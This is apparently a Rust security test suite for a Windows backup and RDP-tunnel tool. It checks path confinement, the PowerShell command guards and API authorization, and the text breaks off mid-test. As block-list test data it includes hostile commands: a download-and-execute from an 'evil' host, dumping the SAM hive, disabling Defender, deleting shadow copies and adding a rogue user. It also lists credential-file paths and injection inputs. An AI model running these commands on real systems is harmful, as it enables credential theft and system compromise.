//! Integration & security test suite for Windows Server remote access, SSH-RDP loopback tunnel,
//! PowerShell execution guards, path confinement, and backup support.

mod common;
use common::*;

use mavltbackup::common::remote_path::{
    guard_destructive_path_for_os, guard_sensitive_read_path_for_os,
    is_canonical_path_within_roots_for_os, normalize_remote_path_for_os, RemoteOs,
};
use mavltbackup::common::windows_path::{
    build_powershell_invocation, encode_powershell_utf16le_b64, validate_windows_zip_members,
};
use mavltbackup::config::detect_server_security_changes;
use mavltbackup::engine::transfer::{decode_checksum_bytes, parse_checksum_text};
use mavltbackup::security::exec_guard::{
    audit_dangerous_ops_command_for_os, audit_dangerous_script_for_os,
    build_safe_exec_invocation_for_os, validate_pre_exec_for_job_os,
};
use mavltbackup::ssh::rdp_tunnel::{build_rdp_connection_file, RdpTunnelManager};
use mavltbackup::ssh::win_setup_script::{
    generate_windows_setup_script, WindowsSetupScriptOptions,
};

#[test]
fn test_windows_config_toml_backward_compat_validation_and_security_diff() {
    // Legacy TOML without `os`, `rdp_port`, or `allow_rdp` must default cleanly to Linux.
    let legacy_toml = r#"
[[servers]]
id = "legacy-linux"
name = "Legacy Linux"

[servers.ssh]
host = "192.0.2.10"
port = 22
username = "ops"
auth_method = "password"
password_ref = "keyring:ops-pass"
"#;
    let parsed: AppConfig = toml::from_str(legacy_toml).expect("legacy TOML parses");
    assert_eq!(parsed.servers.len(), 1);
    assert_eq!(parsed.servers[0].os, RemoteOs::Linux);
    assert_eq!(parsed.servers[0].rdp_port, 3389);
    assert!(!parsed.servers[0].capabilities.allow_rdp);

    // Valid Windows Server + Windows backup job TOML round-trip & validation.
    let win_toml = r#"
[security]
allow_remote_exec = true

[[servers]]
id = "win-sql-01"
name = "Windows SQL Server"
os = "windows"
rdp_port = 3389
rdp_target_host = "127.0.0.1"
default_path = "D:\\SQLBackups"

[servers.ssh]
host = "192.0.2.50"
port = 22
username = "mvb-ops"
auth_method = "password"
password_ref = "keyring:win-ops"

[servers.capabilities]
allow_diagnostics = true
allow_file_write = false
allow_file_delete = false
allow_remote_exec = false
allow_rdp = true
allowed_paths = ["D:\\SQLBackups", "C:\\inetpub\\backups"]

[[jobs]]
id = "win-sql-daily"
name = "SQL Server 每日备份"
os = "windows"

[jobs.schedule]
cron = "0 3 * * *"

[jobs.ssh]
host = "192.0.2.50"
port = 22
username = "mvb-backup"
auth_method = "password"
password_ref = "keyring:win-backup"

[jobs.source]
mode = "latest"
remote_path = "D:\\SQLBackups"
pattern = "*.bak"

[jobs.pre_exec]
enabled = true
mode = "script_path"
script_path = "D:\\SQLBackups\\export.ps1"

[jobs.destination]
local_dir = "/tmp/win-sql-backups"
"#;
    let mut cfg: AppConfig = toml::from_str(win_toml).expect("Windows TOML parses");
    assert_eq!(cfg.servers[0].os, RemoteOs::Windows);
    assert!(cfg.servers[0].capabilities.allow_rdp);
    assert_eq!(cfg.jobs[0].os, RemoteOs::Windows);
    cfg.validate()
        .expect("valid Windows config passes validation");

    // Security diff detects OS switch, RDP capability grant, and case-insensitive allowed_paths.
    let old_srv = cfg.servers[0].clone();
    let mut same_case_diff = old_srv.clone();
    same_case_diff.capabilities.allowed_paths =
        vec!["/d:/sqlbackups".into(), "/c:/inetpub/backups".into()];
    assert!(
        detect_server_security_changes(Some(&old_srv), &same_case_diff).is_empty(),
        "case-only difference in Windows allowed_paths should not look like privilege escalation"
    );

    let mut escalated = old_srv.clone();
    escalated.rdp_port = 13389;
    escalated.os = RemoteOs::Linux;
    let changes = detect_server_security_changes(Some(&old_srv), &escalated);
    assert!(changes.iter().any(|c| c.contains("操作系统")));
    assert!(changes.iter().any(|c| c.contains("RDP")));

    // Invalid Windows paths (UNC, ADS, traversal) and invalid rdp_port must be rejected.
    cfg.servers[0].capabilities.allowed_paths = vec![r"\\fileserver\share\backups".into()];
    assert!(cfg.validate().is_err(), "UNC path must be rejected");
    cfg.servers[0].capabilities.allowed_paths = vec![r"D:\SQLBackups".into()];
    cfg.servers[0].rdp_port = 0;
    assert!(cfg.validate().is_err(), "rdp_port=0 must be rejected");
    cfg.servers[0].rdp_port = 3389;
    cfg.jobs[0].source.remote_path = r"D:\Backups\file.bak:hidden_ads".into();
    assert!(cfg.validate().is_err(), "NTFS ADS path must be rejected");
}

#[test]
fn test_windows_path_confinement_sensitive_destructive_and_zip_slip_guards() {
    // Canonical normalization
    assert_eq!(
        normalize_remote_path_for_os(RemoteOs::Windows, r"d:\SQLBackups\prod.bak").unwrap(),
        "/D:/SQLBackups/prod.bak"
    );
    assert_eq!(
        normalize_remote_path_for_os(RemoteOs::Windows, "C:\\").unwrap(),
        "/C:/"
    );
    assert_eq!(
        normalize_remote_path_for_os(RemoteOs::Windows, "/").unwrap(),
        "/"
    );

    // Case-insensitive full-segment root confinement
    let roots = vec![normalize_remote_path_for_os(RemoteOs::Windows, r"D:\Backups").unwrap()];
    let child_ok =
        normalize_remote_path_for_os(RemoteOs::Windows, r"d:\backups\sql\db.bak").unwrap();
    let sibling_bad =
        normalize_remote_path_for_os(RemoteOs::Windows, r"D:\BackupsEvil\db.bak").unwrap();
    let other_drive =
        normalize_remote_path_for_os(RemoteOs::Windows, r"C:\Windows\System32\cmd.exe").unwrap();
    assert!(is_canonical_path_within_roots_for_os(
        RemoteOs::Windows,
        &child_ok,
        &roots
    ));
    assert!(!is_canonical_path_within_roots_for_os(
        RemoteOs::Windows,
        &sibling_bad,
        &roots
    ));
    assert!(!is_canonical_path_within_roots_for_os(
        RemoteOs::Windows,
        &other_drive,
        &roots
    ));

    // Sensitive credential hives & SSH private keys blocked
    for bad in [
        r"C:\Windows\System32\config\SAM",
        r"c:\windows\ntds\ntds.dit",
        r"C:\ProgramData\ssh\ssh_host_ed25519_key",
        r"C:\Users\Administrator\.ssh\id_ed25519",
    ] {
        let norm = normalize_remote_path_for_os(RemoteOs::Windows, bad).unwrap();
        assert!(
            guard_sensitive_read_path_for_os(RemoteOs::Windows, &norm).is_err(),
            "expected sensitive path to be blocked: {bad}"
        );
    }
    let sshd_cfg =
        normalize_remote_path_for_os(RemoteOs::Windows, r"C:\ProgramData\ssh\sshd_config").unwrap();
    assert!(guard_sensitive_read_path_for_os(RemoteOs::Windows, &sshd_cfg).is_ok());

    // Destructive critical Windows paths blocked
    for critical in [
        "/",
        r"C:\",
        r"C:\Windows",
        r"c:\windows\system32",
        r"C:\Program Files",
        r"C:\Users",
    ] {
        let norm = normalize_remote_path_for_os(RemoteOs::Windows, critical).unwrap();
        assert!(
            guard_destructive_path_for_os(RemoteOs::Windows, &norm).is_err(),
            "expected critical Windows path deletion to be blocked: {critical}"
        );
    }
    let safe_del =
        normalize_remote_path_for_os(RemoteOs::Windows, r"D:\Backups\old-dump.bak").unwrap();
    assert!(guard_destructive_path_for_os(RemoteOs::Windows, &safe_del).is_ok());

    // Zip-Slip & reserved device names blocked before extraction
    assert!(validate_windows_zip_members("app/config.json\napp/data/dump.bak").is_ok());
    assert!(validate_windows_zip_members("../Windows/System32/evil.dll").is_err());
    assert!(validate_windows_zip_members("C:\\evil.exe").is_err());
    assert!(validate_windows_zip_members("sub/CON.txt").is_err());
    assert!(validate_windows_zip_members("sub/file.txt:ads").is_err());
}

#[test]
fn test_windows_powershell_exec_guard_and_utf16le_encoding() {
    // Dangerous PowerShell / CMD commands must be blocked.
    for dangerous in [
        "Format-Volume -DriveLetter D -Confirm:$false",
        "Clear-Disk -Number 0 -RemoveData",
        "Remove-Item -Path C:\\Windows\\System32 -Recurse -Force",
        "Stop-Service sshd -Force",
        "Set-MpPreference -DisableRealtimeMonitoring $true",
        "vssadmin delete shadows /all /quiet",
        "reg save HKLM\\SAM C:\\temp\\sam.hive",
        "IEX (New-Object Net.WebClient).DownloadString('http://evil/p.ps1')",
        "powershell -EncodedCommand ZQBjAGgAbwAgAGgAaQA=",
        "net user hacker Pass123! /add",
    ] {
        assert!(
            audit_dangerous_script_for_os(RemoteOs::Windows, dangerous, true).is_err(),
            "expected dangerous Windows script to be blocked: {dangerous}"
        );
    }

    // Ops terminal also blocks redirections & nested shells.
    assert!(audit_dangerous_ops_command_for_os(
        RemoteOs::Windows,
        "Get-Process | Out-File C:\\tmp\\p.txt",
        true
    )
    .is_err());
    assert!(audit_dangerous_ops_command_for_os(
        RemoteOs::Windows,
        "Get-Service | Where-Object Status -eq Running | Select-Object -First 20",
        true
    )
    .is_ok());

    // Safe SQL Server backup script passes audit & compiles to UTF-16LE `-EncodedCommand`.
    let safe_script = r#"
$ErrorActionPreference = 'Stop'
Compress-Archive -Path 'D:\AppData\*' -DestinationPath 'D:\Backups\app.zip' -Force
Get-FileHash -Algorithm SHA256 -Path 'D:\Backups\app.zip'
"#;
    assert!(audit_dangerous_script_for_os(RemoteOs::Windows, safe_script, true).is_ok());

    let sec = SecurityConfig {
        allow_remote_exec: true,
        allow_inline_scripts: true,
        ..SecurityConfig::default()
    };
    let pre = PreExecConfig {
        enabled: true,
        mode: PreExecMode::ScriptPath,
        script_path: Some(r"D:\Backups\export.ps1".into()),
        args: vec!["--tenant=acme".into()],
        ..PreExecConfig::default()
    };
    validate_pre_exec_for_job_os(RemoteOs::Windows, &pre, None, &sec)
        .expect("safe .ps1 script_path validates");
    let (inv_cmd, _inv_stdin) = build_safe_exec_invocation_for_os(RemoteOs::Windows, &pre, &sec)
        .expect("safe Windows invocation builds");
    assert!(inv_cmd.contains("powershell.exe"));
    assert!(inv_cmd.contains("-EncodedCommand"));

    // PowerShell UTF-16LE Base64 helper produces valid invocation & stdin fallback for huge scripts.
    let (cmd, stdin) = build_powershell_invocation("Write-Output '你好 Windows'");
    assert!(cmd.contains("-EncodedCommand"));
    assert!(stdin.is_none());
    let b64 = encode_powershell_utf16le_b64("ok");
    assert!(!b64.is_empty());

    let huge = "Write-Output 'x';\n".repeat(500);
    let (big_cmd, big_stdin) = build_powershell_invocation(&huge);
    assert!(big_cmd.contains("-Command -"));
    assert!(big_stdin.is_some());
}

#[test]
fn test_windows_checksum_utf16le_and_get_filehash_formats() {
    let hex = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

    // PowerShell `Out-File` UTF-16LE with BOM
    let utf16_text = format!("{hex}  prod-db.bak\r\n");
    let mut utf16le_bytes = vec![0xFFu8, 0xFEu8];
    for u in utf16_text.encode_utf16() {
        utf16le_bytes.extend_from_slice(&u.to_le_bytes());
    }
    let decoded = decode_checksum_bytes(&utf16le_bytes);
    assert_eq!(parse_checksum_text(&decoded, 64).as_deref(), Some(hex));

    // UTF-8 with BOM + PowerShell `Get-FileHash | Format-List` style
    let mut utf8_bom = vec![0xEFu8, 0xBBu8, 0xBFu8];
    utf8_bom.extend_from_slice(
        format!(
            "Algorithm : SHA256\r\nHash      : {}\r\nPath      : D:\\SQLBackups\\prod-db.bak\r\n",
            hex.to_uppercase()
        )
        .as_bytes(),
    );
    let decoded_utf8 = decode_checksum_bytes(&utf8_bom);
    assert_eq!(parse_checksum_text(&decoded_utf8, 64).as_deref(), Some(hex));
}

#[test]
fn test_windows_setup_script_generator_handles_admin_acl_and_validates_inputs() {
    let script = generate_windows_setup_script(&WindowsSetupScriptOptions {
        ssh_port: 2222,
        allowed_client_ip: Some("192.168.1.50".into()),
        username: Some("mvb-backup".into()),
        create_user: true,
        public_key: Some("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKeyMaterial mvb".into()),
        backup_dir: Some(r"D:\Backups".into()),
        enable_rdp_tunnel: true,
        set_powershell_default: true,
    })
    .expect("setup script generates");
    assert!(script.contains("OpenSSH.Server"));
    assert!(script.contains("Port 2222"));
    assert!(script.contains("AllowTcpForwarding yes"));
    assert!(script.contains("administrators_authorized_keys"));
    assert!(script.contains("192.168.1.50"));
    assert!(script.contains(r"D:\Backups"));
    assert!(script.contains("TermService"));

    // Rejects private keys or multiline injection in public_key
    assert!(generate_windows_setup_script(&WindowsSetupScriptOptions {
        public_key: Some("-----BEGIN OPENSSH PRIVATE KEY-----".into()),
        ..Default::default()
    })
    .is_err());
    assert!(generate_windows_setup_script(&WindowsSetupScriptOptions {
        username: Some("bad user; rm".into()),
        ..Default::default()
    })
    .is_err());
}

#[tokio::test]
async fn test_windows_web_api_endpoints_and_rdp_authorization() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};

    let tmp = TempDir::new().unwrap();
    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());

    // Pre-register a Windows server (allow_rdp = false) and a Linux server
    cfg.servers.push(ServerConfig {
        id: "win-app-1".into(),
        name: "Win App 1".into(),
        os: RemoteOs::Windows,
        access_mode: mavltbackup::config::ServerAccessMode::Ssh,
        group: Some("Windows".into()),
        tags: vec!["IIS".into()],
        notes: None,
        default_path: Some("/D:/Backups".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "192.0.2.88".into(),
            port: 22,
            username: "mvb-ops".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:win-pass".into()),
            host_key_policy: Some(HostKeyPolicy::Strict),
            connect_timeout_secs: 20,
            io_timeout_secs: 60,
            keepalive_interval_secs: 15,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: false,
            allow_file_write: true,
            allow_file_delete: false,
            allow_remote_exec: false,
            allow_rdp: false,
            allowed_paths: vec!["/D:/Backups".into()],
        },
    });
    cfg.servers.push(ServerConfig {
        id: "linux-1".into(),
        name: "Linux 1".into(),
        os: RemoteOs::Linux,
        access_mode: mavltbackup::config::ServerAccessMode::Ssh,
        group: None,
        tags: vec![],
        notes: None,
        default_path: Some("/srv".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "192.0.2.99".into(),
            port: 22,
            username: "ops".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:linux-pass".into()),
            host_key_policy: Some(HostKeyPolicy::Strict),
            connect_timeout_secs: 20,
            io_timeout_secs: 60,
            keepalive_interval_secs: 15,
            jump_host: None,
        },
        capabilities: ServerCapabilities::default(),
    });
    let cfg_path = tmp.path().join("config.toml");
    cfg.save_atomic(&cfg_path).unwrap();
    db.upsert_secret_binding("win-pass", "ops", &[]).unwrap();
    db.upsert_secret_binding("linux-pass", "ops", &[]).unwrap();

    let (base, web, _, _, _) = spawn_test_web_server(
        cfg_path,
        cfg,
        db,
        secrets,
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "win-api-page", TEST_ADMIN_PWD).await;

    // 1. List servers exposes `os`, `rdp_port`, and `capabilities.allow_rdp`.
    let list: Vec<Value> = sess
        .get("/api/servers")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let win = list.iter().find(|s| s["id"] == "win-app-1").unwrap();
    assert_eq!(win["os"], "windows");
    assert_eq!(win["rdp_port"], 3389);
    assert_eq!(win["capabilities"]["allow_rdp"], false);

    // 2. Setup script generator API returns PowerShell script and rejects invalid input.
    let script_resp: Value = sess
        .post("/api/servers/windows-setup-script")
        .json(&json!({
            "ssh_port": 22,
            "username": "mvb-backup",
            "backup_dir": "D:\\Backups",
            "enable_rdp_tunnel": true
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(script_resp["script"]
        .as_str()
        .unwrap()
        .contains("OpenSSH.Server"));

    let bad_script = sess
        .post("/api/servers/windows-setup-script")
        .json(&json!({ "public_key": "-----BEGIN PRIVATE KEY-----" }))
        .send()
        .await
        .unwrap();
    assert_eq!(bad_script.status(), Http::BAD_REQUEST);

    // 3. RDP status works, while RDP open is denied when allow_rdp = false (or on Linux).
    let rdp_st: Value = sess
        .get("/api/servers/win-app-1/rdp-tunnel")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(rdp_st["active"], false);
    assert_eq!(rdp_st["allow_rdp"], false);

    let rdp_denied = sess
        .post("/api/servers/win-app-1/rdp-tunnel")
        .json(&json!({}))
        .send()
        .await
        .unwrap();
    assert_eq!(rdp_denied.status(), Http::FORBIDDEN);

    let rdp_linux_denied = sess
        .post("/api/servers/linux-1/rdp-tunnel")
        .json(&json!({}))
        .send()
        .await
        .unwrap();
    assert_eq!(rdp_linux_denied.status(), Http::FORBIDDEN);

    // 4. `.rdp` download returns 404 when tunnel is not active.
    let rdp_file_404 = sess
        .get("/api/servers/win-app-1/rdp-file")
        .send()
        .await
        .unwrap();
    assert_eq!(rdp_file_404.status(), Http::NOT_FOUND);

    // 5. `chmod` is cleanly rejected on Windows servers, and `drives` is rejected on Linux servers.
    let chmod_resp = sess
        .post("/api/files/chmod")
        .json(&json!({
            "server_id": "win-app-1",
            "path": "/D:/Backups/test.txt",
            "mode": "0755"
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(chmod_resp.status(), Http::BAD_REQUEST);

    let drives_linux = sess
        .post("/api/servers/linux-1/drives")
        .send()
        .await
        .unwrap();
    assert_eq!(drives_linux.status(), Http::BAD_REQUEST);

    web.abort();
}

#[tokio::test]
async fn test_ssh_rdp_loopback_tunnel_forwarding_and_session_teardown() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let tmp = TempDir::new().unwrap();
    let (_cfg, _db, secrets, verifier, _runner) = build_test_harness(tmp.path());

    // Spawn a local TCP echo server standing in for Windows TermService (RDP :3389).
    // Loops so it serves both the tunnel reachability probe and subsequent client connections.
    let rdp_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mock_rdp_port = rdp_listener.local_addr().unwrap().port();
    let rdp_echo_task = tokio::spawn(async move {
        while let Ok((mut sock, _)) = rdp_listener.accept().await {
            tokio::spawn(async move {
                let mut buf = [0u8; 256];
                if let Ok(n) = sock.read(&mut buf).await {
                    if n > 0 {
                        let _ = sock.write_all(&buf[..n]).await;
                    }
                }
            });
        }
    });

    // Spawn in-process SSH server with direct-tcpip enabled.
    let (ssh_port, ssh_handle) = spawn_test_ssh_server(
        tmp.path().to_path_buf(),
        MockAuthPolicy {
            expected_user: "win-admin".into(),
            expected_password: Some("win-secret-pass".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: true,
        },
        deterministic_ed25519(188),
        0,
    )
    .await;

    secrets
        .set("win-rdp-pass", &SecretString::new("win-secret-pass"), true)
        .unwrap();
    let ssh_cfg = SshConfig {
        host: "127.0.0.1".into(),
        port: ssh_port,
        username: "win-admin".into(),
        auth_method: AuthMethod::Password,
        private_key_path: None,
        passphrase_ref: None,
        password_ref: Some("vault:win-rdp-pass".into()),
        host_key_policy: Some(HostKeyPolicy::Tofu),
        connect_timeout_secs: 15,
        io_timeout_secs: 30,
        keepalive_interval_secs: 15,
        jump_host: None,
    };

    let mgr = RdpTunnelManager::new();
    let info = mgr
        .open_tunnel(
            "sess-A",
            "win-srv-1",
            &ssh_cfg,
            "127.0.0.1",
            mock_rdp_port,
            HostKeyPolicy::Tofu,
            None,
            &verifier,
            &secrets,
        )
        .await
        .expect("SSH-RDP loopback tunnel opens");

    assert!(info.local_bind.starts_with("127.0.0.1:"));
    assert_eq!(info.remote_target, format!("127.0.0.1:{mock_rdp_port}"));

    // Generated `.rdp` file points at local loopback and NEVER embeds credentials.
    let rdp_file = build_rdp_connection_file(info.local_port, &info.username);
    assert!(rdp_file.contains(&format!("full address:s:127.0.0.1:{}", info.local_port)));
    assert!(rdp_file.contains("prompt for credentials:i:1"));
    assert!(!rdp_file.contains("win-secret-pass"));

    // Send payload through the local loopback tunnel and verify round-trip echo.
    let mut client = TcpStream::connect(&info.local_bind).await.unwrap();
    client.write_all(b"RDP-HANDSHAKE-PROBE").await.unwrap();
    let mut resp = [0u8; 32];
    let n = client.read(&mut resp).await.unwrap();
    assert_eq!(&resp[..n], b"RDP-HANDSHAKE-PROBE");
    drop(client);

    // Session-bound isolation: another session must NOT see sess-A's tunnel.
    assert!(mgr.status("sess-B", "win-srv-1").await.is_none());
    let st = mgr.status("sess-A", "win-srv-1").await.unwrap();
    assert!(st.total_connections >= 1);

    // Tearing down sess-A immediately closes the tunnel.
    let closed_count = mgr.close_for_session("sess-A").await;
    assert_eq!(closed_count, 1);
    assert!(mgr.status("sess-A", "win-srv-1").await.is_none());

    rdp_echo_task.abort();
    ssh_handle.abort();
}

#[test]
fn test_windows_rdp_direct_config_validation_and_security_diff() {
    use mavltbackup::config::ServerAccessMode;

    let rdp_toml = r#"
[[servers]]
id = "win-direct-01"
name = "Windows RDP Direct"
os = "windows"
access_mode = "rdp_direct"
rdp_port = 13389
rdp_domain = "CORP"
rdp_tls_fingerprint = "SHA256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
rdp_shared_dir = "/tmp"

[servers.ssh]
host = "192.0.2.77"
port = 22
username = "Administrator"
auth_method = "password"
password_ref = "vault:win-rdp-pass"
"#;
    let mut cfg: AppConfig = toml::from_str(rdp_toml).expect("rdp_direct TOML parses");
    assert_eq!(cfg.servers[0].access_mode, ServerAccessMode::RdpDirect);
    assert!(cfg.servers[0].uses_direct_rdp());
    assert!(!cfg.servers[0].uses_ssh());
    assert_eq!(cfg.servers[0].effective_rdp_username(), "Administrator");
    assert_eq!(
        cfg.servers[0].effective_rdp_password_ref(),
        Some("vault:win-rdp-pass")
    );
    cfg.validate()
        .expect("valid RdpDirect server config passes validation");

    // Security diff catches access_mode, TLS fingerprint, domain, and shared_dir changes.
    let old_srv = cfg.servers[0].clone();
    let mut mutated = old_srv.clone();
    mutated.access_mode = ServerAccessMode::SshAndRdp;
    mutated.rdp_shared_dir = Some(std::path::PathBuf::from("/var/tmp"));
    mutated.rdp_tls_fingerprint = None;
    let changes = detect_server_security_changes(Some(&old_srv), &mutated);
    assert!(changes.iter().any(|c| c.contains("接入模式")));
    assert!(changes.iter().any(|c| c.contains("共享目录")));
    assert!(changes.iter().any(|c| c.contains("证书指纹")));

    // Rejects rdp_direct on Linux.
    cfg.servers[0].os = RemoteOs::Linux;
    assert!(
        cfg.validate().is_err(),
        "rdp_direct must be rejected on Linux"
    );
    cfg.servers[0].os = RemoteOs::Windows;

    // Rejects malformed rdp_tls_fingerprint.
    cfg.servers[0].rdp_tls_fingerprint = Some("SHA256:not-a-valid-hex".into());
    assert!(
        cfg.validate().is_err(),
        "malformed RDP TLS fingerprint must be rejected"
    );
    cfg.servers[0].rdp_tls_fingerprint = None;

    // Rejects rdp_direct with missing password.
    cfg.servers[0].ssh.password_ref = None;
    cfg.servers[0].rdp_password_ref = None;
    assert!(
        cfg.validate().is_err(),
        "rdp_direct without any password reference must be rejected"
    );
}

#[tokio::test]
async fn test_windows_rdp_direct_web_api_tickets_isolation_and_logout_revocation() {
    use mavltbackup::config::ServerAccessMode;
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};

    let tmp = TempDir::new().unwrap();
    let shared_tmp = TempDir::new().unwrap();
    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    cfg.security.step_up_on_remote_exec = true;

    secrets
        .set(
            "win-rdp-direct-pw",
            &SecretString::new("SuperSecretRdp!"),
            true,
        )
        .unwrap();
    db.upsert_secret_binding("win-rdp-direct-pw", "ops", &["192.0.2.77:13389".into()])
        .unwrap();

    cfg.servers.push(ServerConfig {
        id: "win-rdp-direct".into(),
        name: "Win Direct RDP".into(),
        os: RemoteOs::Windows,
        access_mode: ServerAccessMode::RdpDirect,
        group: Some("Windows".into()),
        tags: vec!["RDP".into()],
        notes: None,
        default_path: None,
        rdp_port: 13389,
        rdp_target_host: None,
        rdp_domain: Some("CORP".into()),
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: Some(
            "SHA256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef".into(),
        ),
        rdp_shared_dir: Some(shared_tmp.path().to_path_buf()),
        ssh: SshConfig {
            host: "192.0.2.77".into(),
            port: 22,
            username: "Administrator".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:win-rdp-direct-pw".into()),
            host_key_policy: Some(HostKeyPolicy::Strict),
            connect_timeout_secs: 20,
            io_timeout_secs: 60,
            keepalive_interval_secs: 15,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: false,
            allow_file_write: false,
            allow_file_delete: false,
            allow_remote_exec: false,
            allow_rdp: true,
            allowed_paths: vec![],
        },
    });

    // SSH-key Windows server with allow_rdp=true but no stored password (requires one-time password).
    cfg.servers.push(ServerConfig {
        id: "win-key-only".into(),
        name: "Win Key Only".into(),
        os: RemoteOs::Windows,
        access_mode: ServerAccessMode::Ssh,
        group: None,
        tags: vec![],
        notes: None,
        default_path: Some("/D:/Backups".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "192.0.2.78".into(),
            port: 22,
            username: "mvb-ops".into(),
            auth_method: AuthMethod::PrivateKey,
            private_key_path: Some("/tmp/dummy_key".into()),
            passphrase_ref: None,
            password_ref: None,
            host_key_policy: Some(HostKeyPolicy::Strict),
            connect_timeout_secs: 20,
            io_timeout_secs: 60,
            keepalive_interval_secs: 15,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: false,
            allow_file_write: false,
            allow_file_delete: false,
            allow_remote_exec: false,
            allow_rdp: true,
            allowed_paths: vec![],
        },
    });

    let cfg_path = tmp.path().join("config.toml");
    cfg.save_atomic(&cfg_path).unwrap();

    let (base, web, _, _, _) = spawn_test_web_server(
        cfg_path,
        cfg,
        db,
        secrets,
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "rdp-direct-page", TEST_ADMIN_PWD).await;

    // 1. Inventory exposes access_mode, rdp_domain, rdp_tls_fingerprint, rdp_shared_dir.
    let list: Vec<Value> = sess
        .get("/api/servers")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let srv = list.iter().find(|s| s["id"] == "win-rdp-direct").unwrap();
    assert_eq!(srv["access_mode"], "rdp_direct");
    assert_eq!(srv["rdp_port"], 13389);
    assert_eq!(srv["rdp_domain"], "CORP");
    assert!(srv["rdp_tls_fingerprint"]
        .as_str()
        .unwrap()
        .starts_with("SHA256:"));

    // 2. SSH-only endpoints (drives, SFTP list, SSH tunnel open) are blocked cleanly on rdp_direct.
    let drives_blocked = sess
        .post("/api/servers/win-rdp-direct/drives")
        .send()
        .await
        .unwrap();
    assert_eq!(drives_blocked.status(), Http::FORBIDDEN);

    let sftp_blocked = sess
        .post("/api/files/list")
        .json(&json!({ "server_id": "win-rdp-direct", "path": "/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(sftp_blocked.status(), Http::FORBIDDEN);

    // 3. Password-free direct `.rdp` download contains exact endpoint, domain\user, disabled wildcard drive redirect, and NO password.
    let rdp_file_resp = sess
        .get("/api/servers/win-rdp-direct/rdp-direct-file")
        .send()
        .await
        .unwrap();
    assert_eq!(rdp_file_resp.status(), Http::OK);
    let rdp_body = rdp_file_resp.text().await.unwrap();
    assert!(rdp_body.contains("full address:s:192.0.2.77:13389"));
    assert!(rdp_body.contains("username:s:CORP\\Administrator"));
    assert!(rdp_body.contains("drivestoredirect:s:\r\n"));
    assert!(!rdp_body.contains("drivestoredirect:s:*"));
    assert!(rdp_body.contains("prompt for credentials:i:1"));
    assert!(!rdp_body.contains("SuperSecretRdp!"));

    // 4. SSH-key server without saved password prompts with `rdp_password_required`.
    let no_pw_resp = sess
        .post("/api/servers/win-key-only/rdp-session")
        .json(&json!({ "width": 1280, "height": 800 }))
        .send()
        .await
        .unwrap();
    assert_eq!(no_pw_resp.status(), Http::BAD_REQUEST);
    let no_pw_json: Value = no_pw_resp.json().await.unwrap();
    assert_eq!(no_pw_json["code"], "rdp_password_required");

    // 5. Creating a Web RDP session without shared_dir succeeds directly, whereas enabling local
    //    shared_dir mounting requires explicit step-up confirmation before issuing the ticket.
    let plain_resp = sess
        .post("/api/servers/win-rdp-direct/rdp-session")
        .json(&json!({ "width": 1440, "height": 900, "enable_shared_dir": false }))
        .send()
        .await
        .unwrap();
    assert_eq!(plain_resp.status(), Http::OK);

    let shared_no_su = sess
        .post("/api/servers/win-rdp-direct/rdp-session")
        .json(&json!({ "width": 1440, "height": 900, "enable_shared_dir": true }))
        .send()
        .await
        .unwrap();
    assert_eq!(shared_no_su.status(), Http::FORBIDDEN);

    let ticket_resp = sess
        .confirmed(
            sess.post("/api/servers/win-rdp-direct/rdp-session")
                .json(&json!({ "width": 1440, "height": 900, "enable_shared_dir": true })),
        )
        .await;
    assert_eq!(ticket_resp.status(), Http::OK);
    let ticket_json: Value = ticket_resp.json().await.unwrap();
    assert_eq!(ticket_json["mode"], "direct");
    assert_eq!(ticket_json["shared_dir_active"], true);
    let ticket = ticket_json["ticket"].as_str().unwrap().to_string();
    assert!(!ticket.is_empty());

    // 6. WebSocket upgrade rejects bogus tickets (401) and cross-origin requests (403).
    let bogus_ws = sess
        .client
        .get(format!(
            "{base}/api/servers/win-rdp-direct/rdp-ws?ticket=bogus"
        ))
        .header("Origin", &base)
        .send()
        .await
        .unwrap();
    assert_eq!(bogus_ws.status(), Http::UNAUTHORIZED);

    let cross_origin_ws = sess
        .client
        .get(format!(
            "{base}/api/servers/win-rdp-direct/rdp-ws?ticket={ticket}"
        ))
        .header("Origin", "http://evil.example:9999")
